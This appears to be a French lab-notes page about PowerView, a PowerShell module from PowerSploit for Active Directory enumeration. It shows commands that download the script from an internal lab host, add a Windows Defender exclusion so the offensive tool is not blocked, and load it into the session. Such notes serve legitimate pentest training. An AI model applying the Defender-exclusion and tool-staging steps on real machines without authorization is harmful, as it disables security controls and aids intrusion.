---
icon: magnifying-glass
---

# PowerView

{% embed url="https://github.com/PowerShellMafia/PowerSploit" %}

### Objectif de PowerView

**PowerView** est un module PowerShell utilisé pour faire de l’énumération Active Directory.

Il permet notamment de récupérer des informations sur :

* les utilisateurs du domaine ;
* les groupes ;
* les ordinateurs ;
* les sessions actives ;
* les partages réseau ;
* les GPO ;
* les ACL ;
* les contrôleurs de domaine ;
* les relations de forêt et de domaine.

Dans ce lab :

* sur `WS01`, on utilise **PowerView** ;
* sur `WS02`, on utilise plutôt des commandes PowerShell natives ou le module Active Directory.

### Récupération de PowerView

On récupère le script suivant depuis le projet **PowerSploit** :

```bash
PowerSploit/Recon/PowerView.ps1
```

Depuis la machine Windows, on peut le télécharger avec :

```powershell
iwr -uri "http://172.16.0.2:8000/PowerView.ps1" -OutFile "PowerView.ps1"
```

### Problème avec Windows Defender

Par défaut, **Windows Defender** peut bloquer `PowerView.ps1`, car il est souvent détecté comme outil offensif.

Dans un environnement de lab, on peut ajouter le dossier courant en exclusion.

À exécuter en PowerShell administrateur :

```powershell
Add-MpPreference -ExclusionPath (Get-Location).Path
```

Ensuite, on importe PowerView :

```powershell
. .\PowerView.ps1
```

Le point suivi d’un espace permet de charger les fonctions du script dans la session PowerShell actuelle.

<figure><img src="../../.gitbook/assets/image (3195).png" alt=""><figcaption></figcaption></figure>
